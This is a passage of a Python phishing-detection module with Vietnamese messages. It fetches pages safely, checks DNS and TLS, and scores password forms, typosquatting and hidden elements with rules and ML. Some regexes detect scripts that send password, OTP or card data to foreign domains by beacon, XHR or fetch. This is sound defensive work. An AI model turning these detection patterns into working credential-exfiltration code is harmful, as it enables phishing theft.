                self.hidden_iframes += 1
        elif tag_l in {"a", "img", "link"}:
            ref = attr_map.get("href") or attr_map.get("src") or ""
            if ref.lower().startswith(("http://", "https://", "//")):
                self.external_urls.append(ref)
            if tag_l == "link" and "icon" in attr_map.get("rel", "").lower() and ref.lower().startswith(("http://", "https://", "//")):
                self.icon_urls.append(ref)

    def handle_endtag(self, tag: str) -> None:
        tag_l = tag.lower()
        if tag_l == "svg":
            self._svg_depth = max(0, self._svg_depth - 1)
        elif tag_l == "title":
            if self._in_title:
                self._in_title = False
                self._got_page_title = True
        elif tag_l == "script":
            self._in_script = False
        elif tag_l == "style":
            self._in_style = False
        elif tag_l == "form":
            self.active_form = None

    def handle_data(self, data: str) -> None:
        if self._in_title:
            (self.extra_titles[-1] if self.extra_titles else self.title_parts).append(data)
        elif self._in_script:
            self.script_texts.append(data)
        elif self._in_style:
            self.style_texts.append(data)
        elif not self.sensitive_request and _SENSITIVE_PROMPT.search(data):
            self.sensitive_request = True


@dataclass
class Layer2Report:
    url: str
    hostname: str = ""
    resolved_ip: str = ""
    is_private_ip: bool = False
    ssl_valid: bool | None = None
    ssl_issuer: str = ""
    ssl_age_days: int | None = None
    ssl_days_remaining: int | None = None
    http_status: int | None = None
    final_url: str = ""
    redirected_cross_domain: bool = False
    page_title: str = ""
    has_password_form: bool = False
    external_form_action: bool = False
    hidden_iframes: int = 0
    hidden_css_hits: int = 0
    suspicious_js_hits: list[str] = field(default_factory=list)
    typosquat_similarity: float = 0.0
    brand_title_mismatch: bool = False
    html_length: int = 0
    num_forms: int = 0
    num_script_tags: int = 0
    external_resource_count: int = 0
    external_favicon: bool = False
    html_suspicious_kw_count: int = 0
    layer2_ml_prob: float | None = None
    layer2_rule_risk: float = 0.0
    hard_security_alert: bool = False
    layer2_risk: float = 0.0
    signals: list[str] = field(default_factory=list)
    fetch_error: str = ""
    # Opt-in only. Never persist raw page contents in the training set.
    snapshot_html: str = field(default="", repr=False, compare=False)
    # Routing hints only. Keep the trained 21-feature schema unchanged.
    has_sensitive_input: bool = False
    sensitive_request: bool = False

    @property
    def has_web_data(self) -> bool:
        return bool(
            self.resolved_ip and not self.is_private_ip and not self.fetch_error
            and self.http_status is not None and 200 <= self.http_status < 300
            and self.html_length > 0
        )


META_FEATURE_NAMES: tuple[str, ...] = (
    "p1_url",
    "p2_web_ml",
    "rule_risk",
)


def extract_meta_feature_vector(p1: float, l2: Layer2Report) -> list[float]:
    """Build meta-feature vector for the Stacking LogisticRegression Meta-Learner."""
    p2_val = float(l2.layer2_ml_prob) if l2.layer2_ml_prob is not None else float(l2.layer2_risk)
    rule_val = float(l2.layer2_rule_risk)  # 0.0 is a valid rule score.
    return [
        float(p1),
        p2_val,
        rule_val,
    ]


def estimate_rule_risk_from_layer2_row(row: Any) -> float:
    """Compute the same Layer-2 heuristic rule score from a saved layer2_dataset.csv row."""
    risk = 0.0
    typo = float(row.get("typosquat_similarity", 0.0) or 0.0)
    if typo >= 0.95:
        risk += 0.45
    elif typo >= 0.76:
        risk += 0.30

    ssl_flag = float(row.get("ssl_valid_flag", -1.0))
    ssl_age = float(row.get("ssl_age_days", -1.0))
    if ssl_flag == 0.0:
        risk += 0.25
    elif ssl_flag == 1.0 and 0.0 <= ssl_age <= 30.0:
        risk += 0.20

    if float(row.get("brand_title_mismatch", 0.0)) > 0:
        risk += 0.35
    if float(row.get("has_password_form", 0.0)) > 0 and float(row.get("external_form_action", 0.0)) > 0:
        risk += 0.60
    if float(row.get("hidden_iframes", 0.0)) > 0:
        risk += 0.25
    if float(row.get("hidden_css_hits", 0.0)) >= 5:
        risk += 0.03
    js_cnt = float(row.get("suspicious_js_count", 0.0))
    if js_cnt > 0:
        risk += min(0.10, 0.04 * js_cnt)
    if float(row.get("redirected_cross_domain", 0.0)) > 0:
        risk += 0.20
    if float(row.get("external_favicon", 0.0)) > 0:
        risk += 0.03
    return min(1.0, round(risk, 4))


LAYER2_FEATURE_NAMES: tuple[str, ...] = (
    "ssl_valid_flag",
    "ssl_age_days",
    "ssl_days_remaining",
    "ssl_is_young",
    "http_ok",
    "http_status_code",
    "redirected_cross_domain",
    "typosquat_similarity",
    "brand_title_mismatch",
    "has_password_form",
    "external_form_action",
    "hidden_iframes",
    "hidden_css_hits",
    "suspicious_js_count",
    "title_length",
    "html_length",
    "num_forms",
    "num_script_tags",
    "external_resource_count",
    "external_favicon",
    "html_suspicious_kw_count",
)


def extract_layer2_feature_vector(report: Layer2Report) -> list[float]:
    """Convert a Layer2Report into numeric features for Layer-2 ML training/inference."""
    ssl_flag = 1.0 if report.ssl_valid is True else (0.0 if report.ssl_valid is False else -1.0)
    age = float(report.ssl_age_days) if report.ssl_age_days is not None else -1.0
    rem = float(report.ssl_days_remaining) if report.ssl_days_remaining is not None else -1.0
    ssl_young = 1.0 if (report.ssl_age_days is not None and report.ssl_age_days <= 30) else 0.0
    status = float(report.http_status or 0)
    http_ok = 1.0 if (200 <= (report.http_status or 0) < 400) else 0.0
    return [
        ssl_flag,
        age,
        rem,
        ssl_young,
        http_ok,
        status,
        float(int(report.redirected_cross_domain)),
        float(report.typosquat_similarity),
        float(int(report.brand_title_mismatch)),
        float(int(report.has_password_form)),
        float(int(report.external_form_action)),
        float(report.hidden_iframes),
        float(report.hidden_css_hits),
        float(len(report.suspicious_js_hits)),
        float(len(report.page_title or "")),
        float(report.html_length),
        float(report.num_forms),
        float(report.num_script_tags),
        float(report.external_resource_count),
        float(int(report.external_favicon)),
        float(report.html_suspicious_kw_count),
    ]


def _extract_root_domain(hostname: str) -> str:
    host = (hostname or "").lower().strip(".")
    if not host or ":" in host or re.fullmatch(r"[0-9.]+", host):
        return host
    if _SUFFIXES is not None:
        return _SUFFIXES.privatesuffix(host) or host
    for suf in _SHARED_FREE_HOSTING_SUFFIXES:
        if host.endswith("." + suf):
            prefix = host[: -(len(suf) + 1)]
            tenant = prefix.rsplit(".", 1)[-1]
            return f"{tenant}.{suf}" if tenant else host
    return extract_registered_domain(host, include_private=False)


def external_destination(page_url: str, action: str) -> bool:
    """Compare actual web destinations, respecting private hosting suffixes."""
    try:
        dest = urlparse(urljoin(_web_url(page_url), (action or "").strip()))
        if dest.scheme not in {"http", "https"} or not dest.hostname:
            return False
        return _extract_root_domain(dest.hostname) != _extract_root_domain(urlparse(_web_url(page_url)).hostname)
    except ValueError:
        return False


def _is_non_public_ip(ip_obj: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
    return bool(
        not ip_obj.is_global
        or ip_obj.is_multicast
        or ip_obj.is_private
        or ip_obj.is_loopback
        or ip_obj.is_link_local
        or ip_obj.is_reserved
    )


def _check_dns(hostname: str) -> tuple[str, bool]:
    """Resolve all IPv4/IPv6 addresses and block if ANY record points to non-public space."""
    if not hostname:
        return "", False
    clean = hostname.strip("[]")
    try:
        ip_literal = ipaddress.ip_address(clean)
        return str(ip_literal), _is_non_public_ip(ip_literal)
    except ValueError:
        pass
    try:
        infos = socket.getaddrinfo(clean, None, type=socket.SOCK_STREAM)
    except (OSError, UnicodeError):
        return "", False

    public_v4 = ""
    public_any = ""
    for family, _, _, _, sockaddr in infos:
        raw_ip = sockaddr[0].split("%", 1)[0]
        try:
            ip_obj = ipaddress.ip_address(raw_ip)
        except ValueError:
            continue
        if _is_non_public_ip(ip_obj):
            return str(ip_obj), True
        if family == socket.AF_INET and not public_v4:
            public_v4 = str(ip_obj)
        if not public_any:
            public_any = str(ip_obj)
    chosen = public_v4 or public_any
    return (chosen, False) if chosen else ("", False)


def _build_tls_context() -> ssl.SSLContext:
    """Create a default TLS context supplemented with certifi CAs (fixes Windows lazy AIA misses)."""
    ctx = ssl.create_default_context()
    if _certifi is not None:
        try:
            ctx.load_verify_locations(cafile=_certifi.where())
        except OSError:
            pass
    return ctx


def _check_ssl(
    hostname: str,
    timeout: float = 3.0,
    port: int = 443,
    resolved_ip: str | None = None,
) -> tuple[bool | None, str, int | None, int | None]:
    if not hostname:
        return None, "", None, None
    target_addr = resolved_ip or hostname
    try:
        ctx = _build_tls_context()
        with socket.create_connection((target_addr, port), timeout=timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=hostname) as ssock:
                cert = ssock.getpeercert()
    except ssl.SSLCertVerificationError:
        return False, "", None, None
    except (OSError, UnicodeError):
        # Timeout and handshake failures do not establish certificate invalidity.
        return None, "", None, None

    issuer_str = ""
    for rdn in cert.get("issuer", ()):
        for k, v in rdn:
            if k in {"organizationName", "commonName"}:
                issuer_str = v
                break
        if issuer_str:
            break

    now = datetime.now(timezone.utc)
    age_days = None
    not_before = cert.get("notBefore")
    if not_before:
        try:
            dt = datetime.strptime(not_before, "%b %d %H:%M:%S %Y %Z").replace(tzinfo=timezone.utc)
            age_days = max(0, (now - dt).days)
        except ValueError:
            pass

    rem_days = None
    not_after = cert.get("notAfter")
    if not_after:
        try:
            dt_end = datetime.strptime(not_after, "%b %d %H:%M:%S %Y %Z").replace(tzinfo=timezone.utc)
            rem_days = max(0, (dt_end - now).days)
        except ValueError:
            pass
    return True, issuer_str, age_days, rem_days


_JS_TARGET = r"""['"\x60]((?:https?:)?//[^'"\x60\s]+)['"\x60]"""
_XHR_POST = re.compile(r"""\b([\w$]+)\s*\.\s*open\s*\(\s*['"]POST['"]\s*,\s*""" + _JS_TARGET, re.I)
_BEACON = re.compile(r"\bnavigator\s*\.\s*sendBeacon\s*\(\s*" + _JS_TARGET + r"\s*,", re.I)
_FORM_BODY = re.compile(r"\b(?:FormData|password|otp|credentials|cardNumber)\b|\.value\b", re.I)


def _external_js_submission(script: str, active_url: str) -> str:
    # Require a literal destination and form-related data. A telemetry beacon
    # or an unrelated POST on a page with a login widget is insufficient.
    for m in _BEACON.finditer(script):
        data = script[m.end():m.end()+650].split(";", 1)[0]
        if _FORM_BODY.search(data) and external_destination(active_url, m[1]):
            return "sendBeacon"
    for m in _XHR_POST.finditer(script):
        following = script[m.end():m.end()+1000]
        for send in re.finditer(r"\b([\w$]+)\s*\.\s*send\s*\(([^;]{1,650})", following):
            if send[1] == m[1] and _FORM_BODY.search(send[2]) and external_destination(active_url, m[2]):
                return "XMLHttpRequest"
    return ""


def analyze_webpage_content(
    html_text: str,
    original_url: str,
    final_url: str | None = None,
) -> dict[str, Any]:
    """Analyze raw HTML/CSS/JS text without executing any code."""
    parser = _PageStructureParser()
    try:
        parser.feed(html_text)
    except Exception:
        pass

    active_url = _web_url(final_url or original_url)
    orig_host = (urlparse(original_url if "://" in original_url else f"http://{original_url}").hostname or "").lower()
    final_host = (urlparse(active_url if "://" in active_url else f"http://{active_url}").hostname or "").lower()
    final_root = _extract_root_domain(final_host)

    title = " ".join(parser.title_parts).strip()
    titles = [title] + [" ".join(parts).strip() for parts in parser.extra_titles]

    signals: list[str] = []
    risk = 0.0

    # 1. Brand impersonation in <title> vs actual domain
    brand_mismatch = False
    _, site_label, site_suffix, _ = split_domain_parts(final_host)
    if parser.extra_titles:
        signals.append("Trang có nhiều thẻ tiêu đề. Đã kiểm tra cả các tiêu đề bổ sung.")
    for candidate in titles:
        # A brand mentioned by an article does not establish an identity claim.
        match = _TITLE_BRAND.search(candidate)
        if not match:
            continue
        brand = match.group(1).lower()
        named_as_site = (candidate.casefold() == brand or bool(re.search(
            r"sign[ -]?in|log[ -]?in|đăng nhập|xác (?:thực|minh)|verify|online banking|official site",
            candidate, re.I)))
        article = re.search(r"tin tức|thông báo|cảnh báo|lãi suất|news|reports?|hướng dẫn|phân tích", candidate, re.I)
        if (parser.password_inputs or (named_as_site and not article)) and (
                brand not in (site_label, site_suffix) or unexpected_brand_site(final_host) == brand):
            brand_mismatch = True
            risk += 0.35
            signals.append(f"Tiêu đề trang nhắc thương hiệu '{brand}' nhưng tên miền là '{final_host or 'không rõ'}'")
            break

    # 2. Password forms submitting to a different external domain
    def resource_host(ref: str) -> str:
        if not ref.strip():
            return final_host
        try:
            base = urljoin(active_url, parser.base_href.strip())
            dest = urlparse(urljoin(base, ref.strip()))
            return (dest.hostname or "").lower().rstrip(".") if dest.scheme in ("http", "https") else ""
        except ValueError:
            return ""

    has_password = parser.password_inputs > 0
    targets = {parser.form_ids.get(key) if key else index for key, index in parser.password_forms}
    external_form = any(
        dest and _extract_root_domain(dest) != final_root
        for i, action in enumerate(parser.forms) if not has_password or i in targets
        for dest in [resource_host(action)]
    )
    # Restrict static fetch checks to a literal foreign destination and evidence
    # of a form submission. A third-party GET for analytics is insufficient.
    if has_password and not external_form:
        for script in parser.script_texts:
            api = _external_js_submission(script, active_url)
            if api:
                external_form = True
                signals.append(f"Có ô mật khẩu và lệnh {api} có dấu hiệu gửi dữ liệu biểu mẫu ra miền khác.")
                break
            for m in re.finditer(r"\bfetch\s*\(\s*" + _JS_TARGET, script, re.I):
                options = script[m.end():m.end()+650].split(";",1)[0]
                if external_destination(active_url, m[1]) and re.search(
                        r"\bbody\b|\bpost\b|\bformdata\b|password|\.value\b", options, re.I):
                    external_form = True
                    signals.append("Có ô mật khẩu và lệnh fetch gửi dữ liệu ra miền khác. Cần kiểm tra nội dung gửi.")
                    break
            if external_form:
                break
    if has_password and external_form:
        risk += 0.60
        signals.append("Có dấu hiệu biểu mẫu nhạy cảm gửi dữ liệu đến miền ngoài.")
    elif has_password and not active_url.lower().startswith("https://"):
        risk += 0.25
        signals.append("Có ô nhập mật khẩu nhưng chạy trên HTTP không mã hóa")

    # 3. Hidden iframes and hidden CSS tricks
    if parser.hidden_iframes > 0:
        risk += 0.25
        signals.append(f"Phát hiện {parser.hidden_iframes} thẻ <iframe> kích thước 0/ẩn")

    css_blob = "\n".join(parser.style_texts)
    css_hidden_count = parser.hidden_style_hits + len(_HIDDEN_CSS_RE.findall(css_blob))
    if css_hidden_count >= 5:
        risk += 0.03
        signals.append(f"CSS có nhiều đoạn ẩn phần tử ({css_hidden_count} lần)")

    # 4. Suspicious JavaScript patterns (obfuscation / redirect / disable right-click)
    js_blob = "\n".join(parser.script_texts).lower()
    js_hits: list[str] = []
    for pat, desc in _SUSPICIOUS_JS_PATTERNS:
        if pat in js_blob:
            js_hits.append(desc)
    if js_hits:
        risk += min(0.10, 0.04 * len(js_hits))
        signals.append("JavaScript có dấu hiệu đáng ngờ: " + "; ".join(js_hits[:3]))

    # 5. Cross-domain redirect & external resources / favicon / keywords
    redirected_cross = bool(orig_host and final_host and _extract_root_domain(orig_host) != final_root)
    if redirected_cross:
        risk += 0.20
        signals.append(f"Chuyển hướng sang tên miền khác: {orig_host} → {final_host}")

    ext_res_count = 0
    for ext_u in parser.external_urls:
        ext_host = resource_host(ext_u)
        if ext_host and final_root and _extract_root_domain(ext_host) != final_root:
            ext_res_count += 1

    ext_favicon = False
    for ico_u in parser.icon_urls:
        ico_host = resource_host(ico_u)
        if ico_host and final_root and _extract_root_domain(ico_host) != final_root:
            ext_favicon = True
            risk += 0.03
            signals.append(f"Favicon trang web tải từ tên miền khác ({ico_host}) — hay gặp ở trang nhái.")
            break

    html_low = html_text.lower()
    html_kw_hits = sum(
        1 for kw in ("password", "verify", "signin", "login", "account", "suspend", "urgent") if kw in html_low
    )

    return {
        "page_title": title[:120],
        "brand_title_mismatch": brand_mismatch,
        "has_password_form": has_password,
        "has_sensitive_input": parser.has_sensitive_input,
        "sensitive_request": parser.sensitive_request,
        "external_form_action": external_form,
        "hidden_iframes": parser.hidden_iframes,
        "hidden_css_hits": css_hidden_count,
        "suspicious_js_hits": js_hits,
        "redirected_cross_domain": redirected_cross,
        "html_length": len(html_text),
        "num_forms": len(parser.forms),
        "num_script_tags": parser.script_tag_count,
        "external_resource_count": ext_res_count,
        "external_favicon": ext_favicon,
        "html_suspicious_kw_count": html_kw_hits,
        "content_risk": min(1.0, round(risk, 4)),
        "content_signals": signals,
    }


_SHARED_FREE_HOSTING_SUFFIXES: tuple[str, ...] = (
    "weebly.com",
    "vercel.app",
    "pages.dev",
    "netlify.app",
    "github.io",
    "firebaseapp.com",
    "web.app",
    "sites.google.com",
    "blogspot.com",
    "wixsite.com",
    "workers.dev",
    "000webhostapp.com",
    "herokuapp.com",
    "glitch.me",
    "onrender.com",
)


def _is_shared_free_hosting(hostname: str) -> bool:
    h = (hostname or "").lower().strip(".")
    for suf in _SHARED_FREE_HOSTING_SUFFIXES:
        if h.endswith("." + suf):
            return True
    return False


def _web_url(s: str) -> str:
    return s if re.match(r"^[a-z][a-z0-9+.-]*://", s, re.I) else f"http://{s}"


def validate_url_input(raw_url: str) -> tuple[bool, str]:
    s = (raw_url or "").strip()
    if not s:
        return False, "Vui lòng nhập URL cần kiểm tra."
    if len(s) > 4096 or any(ch.isspace() or not ch.isprintable() or ch == "\\" for ch in s):
        return False, "URL quá dài hoặc chứa khoảng trắng hay ký tự không hợp lệ."
    try:
        parsed = urlparse(_web_url(s))
        if parsed.scheme not in {"http", "https"}:
            return False, "Chỉ hỗ trợ liên kết HTTP hoặc HTTPS."
        if parsed.port == 0 or parsed.netloc.endswith(":"):
            return False, "Cổng phải nằm trong khoảng 1–65535."
        if not parsed.hostname or parsed.netloc.count("@") > 1:
            return False, "URL thiếu tên miền."
        host = parsed.hostname.removesuffix(".").encode("idna").decode("ascii")
        if not host:
            return False, "URL thiếu tên miền."
        if ":" in host or re.fullmatch(r"[0-9.]+", host):
            ipaddress.ip_address(host)
        elif host != "localhost" and (
            len(host) > 253 or "." not in host or host.split(".")[-1].isdigit()
            or not all(re.fullmatch(r"[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?", label, re.I)
                       for label in host.split("."))
        ):
            return False, "Tên miền không hợp lệ."
    except (ValueError, UnicodeError):
        return False, "URL không hợp lệ. Hãy kiểm tra tên miền, địa chỉ IP và cổng."
    return True, ""


class _PublicRedirect(HTTPRedirectHandler):
    max_redirections = 5

    def __init__(self, pinned_ips: dict[str, str] | None = None) -> None:
        self._pinned_ips = pinned_ips if pinned_ips is not None else {}

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        if not validate_url_input(newurl)[0]:
            raise URLError("Invalid redirect")
        parsed = urlparse(newurl)
        if parsed.username is not None:
            raise URLError("Invalid redirect")
        target_port = parsed.port or (443 if parsed.scheme == "https" else 80)
        if target_port not in _ALLOWED_WEB_PORTS:
            raise URLError("Blocked redirect port")
        host = (parsed.hostname or "").encode("idna").decode("ascii").lower().rstrip(".")
        address, private = _check_dns(host)
        if not address or private:
            raise URLError("Non-public redirect")
        self._pinned_ips[host] = address
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def _make_pinned_http_connection(pinned_ips: dict[str, str]):
    class _PinnedHTTPConnection(HTTPConnection):
        def connect(self) -> None:
            host_key = (self.host or "").lower().rstrip(".")
            target_ip = pinned_ips.get(host_key)
            if not target_ip:
                raise URLError("Unpinned destination host")
            self.sock = socket.create_connection((target_ip, self.port), self.timeout, self.source_address)
    return _PinnedHTTPConnection


def _make_pinned_https_connection(pinned_ips: dict[str, str]):
    class _PinnedHTTPSConnection(HTTPSConnection):
        def connect(self) -> None:
            host_key = (self.host or "").lower().rstrip(".")
            target_ip = pinned_ips.get(host_key)
            if not target_ip:
                raise URLError("Unpinned destination host")
            raw_sock = socket.create_connection((target_ip, self.port), self.timeout, self.source_address)
            self.sock = self._context.wrap_socket(raw_sock, server_hostname=self.host)
    return _PinnedHTTPSConnection


class _PinnedHTTPHandler(HTTPHandler):
    def __init__(self, pinned_ips: dict[str, str]) -> None:
        super().__init__()
        self._conn_cls = _make_pinned_http_connection(pinned_ips)

    def http_open(self, req):
        return self.do_open(self._conn_cls, req)


class _PinnedHTTPSHandler(HTTPSHandler):
    def __init__(self, pinned_ips: dict[str, str]) -> None:
        super().__init__(context=_build_tls_context())
        self._conn_cls = _make_pinned_https_connection(pinned_ips)

    def https_open(self, req):
        return self.do_open(self._conn_cls, req, context=self._context)


def _read_html(resp) -> str:
    """Limit both wire bytes and decoded output. Never classify undecoded data."""
    encoding = (resp.headers.get("Content-Encoding") or "identity").strip().lower()
    raw = resp.read(MAX_HTML_BYTES)
    if encoding in ("gzip", "x-gzip", "deflate"):
        window = zlib.MAX_WBITS if encoding == "deflate" else zlib.MAX_WBITS + 16
        decoder = zlib.decompressobj(window)
        raw = decoder.decompress(raw, MAX_HTML_BYTES + 1)
        if len(raw) <= MAX_HTML_BYTES and (not decoder.eof or decoder.unused_data):
            raise ValueError("Incomplete or multiple compressed streams")
        raw = raw[:MAX_HTML_BYTES]
    elif encoding != "identity":
        raise ValueError("Unsupported content encoding")
    if b"\x00" in raw or raw.startswith(b"\x1f\x8b"):
        raise ValueError("Binary data")
    html = raw.decode("utf-8-sig", errors="replace")
    if not re.search(r"<(?:[A-Za-z][\w:-]*\b|!doctype\s+html\b)", html, re.I):
        raise ValueError("Missing HTML markup")
    return html


def inspect_url_layer2(raw_url: str, timeout: float = 3.0, ml_model: Any = None,
                       *, capture_html: bool = False) -> Layer2Report:
    valid, error = validate_url_input(raw_url)
    if not valid:
        return Layer2Report(url=raw_url, fetch_error=error)
    url = _web_url(raw_url.strip())
    parsed = urlparse(url)
    hostname = parsed.hostname.encode("idna").decode("ascii").lower().rstrip(".")
    report = Layer2Report(url=url, hostname=hostname)
    if parsed.username is not None:
        report.fetch_error = "Không gửi URL chứa thông tin đăng nhập tới máy chủ."
        return report

    req_port = parsed.port or (443 if parsed.scheme == "https" else 80)
    if req_port not in _ALLOWED_WEB_PORTS:
        report.fetch_error = f"Không kiểm tra nội dung trên cổng phi tiêu chuẩn ({req_port})."
        return report

    ip_str, is_private = _check_dns(hostname)
    report.resolved_ip = ip_str
    report.is_private_ip = is_private

    if is_private:
        report.signals.append(f"Địa chỉ IP nội bộ/LAN ({ip_str}) — thường là thiết bị mạng nội bộ (Router/Modem).")
        report.fetch_error = "Không kiểm tra nội dung địa chỉ nội bộ."
        return report

    pinned_ips: dict[str, str] = {}
    if ip_str:
        pinned_ips[hostname] = ip_str

    typo_match = detect_domain_typosquat(hostname)
    if typo_match is not None:
        brand, sim = typo_match
        report.typosquat_similarity = float(sim)
        report.signals.append(
            f"Tên miền '{hostname}' có dấu hiệu nhái mặt chữ thương hiệu '{brand}' (độ giống {sim:.0%})."
        )
        report.layer2_risk += 0.45 if sim >= 0.95 else 0.30
    else:
        imp_brand = detect_brand_impersonation_in_domain(hostname)
        if imp_brand is not None:
            report.typosquat_similarity = 0.90
            report.signals.append(f"Tên miền chứa '{imp_brand}' nhưng không khớp tên miền tham chiếu.")
            report.layer2_risk += 0.45

    if not ip_str:
        report.signals.append("Tên miền không phân giải được DNS (có thể đã sập, thiếu 'www.' hoặc tên miền giả).")
        report.fetch_error = "Không phân giải được DNS."
        report.layer2_rule_risk = report.layer2_risk
        return report

    # SSL inspection pinned to validated public IP (mitigates DNS rebinding TOCTOU)
    tls_port = (parsed.port or 443) if parsed.scheme == "https" else 443
    ssl_res = _check_ssl(hostname, timeout=timeout, port=tls_port, resolved_ip=ip_str)
    ssl_ok, issuer, age_days = ssl_res[:3]
    rem_days = ssl_res[3] if len(ssl_res) >= 4 else None
    report.ssl_valid = ssl_ok
    report.ssl_issuer = issuer
    report.ssl_age_days = age_days
    report.ssl_days_remaining = rem_days

    if ssl_ok is False:
        report.signals.append(f"Xác minh chứng chỉ TLS trên cổng {tls_port} thất bại.")
        report.layer2_risk += 0.25
    elif ssl_ok is None:
        report.signals.append("Chưa lấy được thông tin chứng chỉ TLS.")
    elif age_days is not None and age_days <= 30:
        report.signals.append(f"Chứng chỉ SSL mới cấp gần đây ({age_days} ngày) — đặc trưng thường gặp ở web mới lập.")
        report.layer2_risk += 0.20

    # Safe bounded HTML fetch pinned to validated public IPs with env proxy disabled
    req = Request(
        url,
        headers={"User-Agent": "Mozilla/5.0 (compatible; ML-Phishing-Inspector/1.0)",
                 "Accept-Encoding": "identity"},
    )
    opener = build_opener(
        ProxyHandler({}),
        _PublicRedirect(pinned_ips),
        _PinnedHTTPHandler(pinned_ips),
        _PinnedHTTPSHandler(pinned_ips),
    )
    try:
        with opener.open(req, timeout=timeout) as resp:
            report.http_status = getattr(resp, "status", None)
            report.final_url = resp.geturl()
            final_parsed = urlparse(_web_url(report.final_url))
            final_host = (final_parsed.hostname or "").lower().rstrip(".")
            if final_host and final_host != hostname:
                # Re-verify TLS and brand impersonation on the actual landing host after redirect
                if final_parsed.scheme == "https":
                    f_port = final_parsed.port or 443
                    f_ssl = _check_ssl(
                        final_host,
                        timeout=timeout,
                        port=f_port,
                        resolved_ip=pinned_ips.get(final_host),
                    )
                    f_ok, f_issuer, f_age = f_ssl[:3]
                    f_rem = f_ssl[3] if len(f_ssl) >= 4 else None
                    report.ssl_valid = f_ok
                    report.ssl_issuer = f_issuer
                    report.ssl_age_days = f_age
                    report.ssl_days_remaining = f_rem
                    if f_ok is False:
                        report.signals.append(f"Chứng chỉ TLS của miền đích '{final_host}' không hợp lệ.")
                        report.layer2_risk += 0.25
                    elif f_age is not None and f_age <= 30 and (age_days is None or age_days > 30):
                        report.signals.append(f"Chứng chỉ SSL của miền đích mới cấp ({f_age} ngày).")
                        report.layer2_risk += 0.20
                if report.typosquat_similarity < 0.76:
                    f_typo = detect_domain_typosquat(final_host)
                    if f_typo is not None:
                        brand, sim = f_typo
                        report.typosquat_similarity = float(sim)
                        report.signals.append(
                            f"Miền đích sau chuyển hướng '{final_host}' có dấu hiệu nhái '{brand}' ({sim:.0%})."
                        )
                        report.layer2_risk += 0.45 if sim >= 0.95 else 0.30
                    else:
                        f_imp = detect_brand_impersonation_in_domain(final_host)
                        if f_imp is not None:
                            report.typosquat_similarity = 0.90
                            report.signals.append(f"Miền đích '{final_host}' chứa thương hiệu '{f_imp}' không khớp miền tham chiếu.")
                            report.layer2_risk += 0.45
            ctype = (resp.headers.get("Content-Type") or "").lower()
            if "text/html" in ctype or "xhtml" in ctype or ctype == "":
                try:
                    html_text = _read_html(resp)
                except (ValueError, zlib.error):
                    report.fetch_error = "Không đọc được HTML hợp lệ hoặc định dạng nén không được hỗ trợ."
                    report.layer2_rule_risk = report.layer2_risk
                    return report
                content_res = analyze_webpage_content(html_text, url, report.final_url)
                if capture_html:
                    report.snapshot_html = html_text
                report.page_title = content_res["page_title"]
                report.brand_title_mismatch = bool(content_res["brand_title_mismatch"])
                report.has_password_form = content_res["has_password_form"]
                report.has_sensitive_input = content_res["has_sensitive_input"]
                report.sensitive_request = content_res["sensitive_request"]
                report.external_form_action = content_res["external_form_action"]
                report.hidden_iframes = content_res["hidden_iframes"]
                report.hidden_css_hits = content_res["hidden_css_hits"]
                report.suspicious_js_hits = content_res["suspicious_js_hits"]
                report.redirected_cross_domain = content_res["redirected_cross_domain"]
                report.html_length = int(content_res["html_length"])
                report.num_forms = int(content_res["num_forms"])
                report.num_script_tags = int(content_res["num_script_tags"])
                report.external_resource_count = int(content_res["external_resource_count"])
                report.external_favicon = bool(content_res["external_favicon"])
                report.html_suspicious_kw_count = int(content_res["html_suspicious_kw_count"])
                report.signals.extend(content_res["content_signals"])
                report.layer2_risk = min(1.0, round(report.layer2_risk + content_res["content_risk"], 4))
            else:
                report.fetch_error = "Phản hồi không phải trang HTML."
    except HTTPError as exc:
        report.http_status = exc.code
        report.fetch_error = f"Máy chủ trả về mã HTTP {exc.code}."
    except (URLError, OSError, ValueError, HTTPException) as exc:
        report.fetch_error = f"Không đọc được trang web ({type(exc).__name__})."

    if not report.signals and report.ssl_valid and report.has_web_data:
        report.signals.append("SSL hợp lệ, không phát hiện dấu hiệu giả mạo trong HTML/CSS/JS tĩnh.")

    report.hard_security_alert = bool(
        report.typosquat_similarity >= 0.76
        or report.brand_title_mismatch
        or (report.has_password_form and report.external_form_action)
    )
    rule_risk = min(1.0, round(report.layer2_risk, 4))
    report.layer2_rule_risk = rule_risk
    report.layer2_risk = rule_risk
    if ml_model is not None and report.has_web_data:
        vec = extract_layer2_feature_vector(report)
        expected_n = getattr(ml_model, "n_features_in_", len(vec))
        if expected_n == len(vec):
            ml_prob = float(ml_model.predict_proba([vec])[0][1])
            report.layer2_ml_prob = round(ml_prob, 4)
            report.layer2_risk = report.layer2_ml_prob
        else:
            report.signals.append("Mô hình web không tương thích với bộ đặc trưng hiện tại.")
    return report


def combine_two_layers(p1: float, l2: Layer2Report | None, meta_model: Any = None) -> float:
    """Return a risk score. Without HTML, only the original URL score is available."""
    if l2 is None or not l2.has_web_data:
        return p1

    p2 = l2.layer2_ml_prob
    rule = l2.layer2_rule_risk
    if p2 is None:
        # No web classifier: do not substitute a heuristic for a trained input.
        score = p1
    else:
        vec = extract_meta_feature_vector(p1, l2)
        if meta_model is not None and getattr(meta_model, "n_features_in_", 3) == len(vec):
            score = float(meta_model.predict_proba([vec])[0, 1])
        else:
            score = (p1 + p2) / 2
        # The stacker already sees both inputs. A single weak web signal
        # should not switch an independent URL override on at p2=0.10.
        if l2.ssl_valid is None:
            # The HTML-only fallback has no certificate evidence. Do not
            # treat its base rate as a second independent confirmation.
            score = .70 * p1 + .30 * p2
        else:
            score = max(score, p2 * min(1., 2*p2))

    hosts_to_check = [h for h in (
        l2.hostname,
        (urlparse(_web_url(l2.final_url)).hostname or "").lower().rstrip(".") if l2.final_url else "",
    ) if h]
    if any(unexpected_brand_site(h) for h in hosts_to_check):
        score = max(score, min(.80, p1))
    if l2.typosquat_similarity >= .99:
        score = max(score, .80)
    if l2.has_password_form and l2.external_form_action:
        score = max(score, .60)
    if l2.hard_security_alert:
        score = max(score, rule)
    if any(_is_shared_free_hosting(h) for h in hosts_to_check):
        # A shared provider's certificate says little about the hosted page.
        score = max(score, p1, rule)
    return min(1.0, round(score, 4))


def verdict_level(score: float, p1: float, l2: Layer2Report | None,
                  threshold: float = DEFAULT_THRESHOLD) -> str:
    """Keep lack of evidence and conflicting evidence separate from the score."""
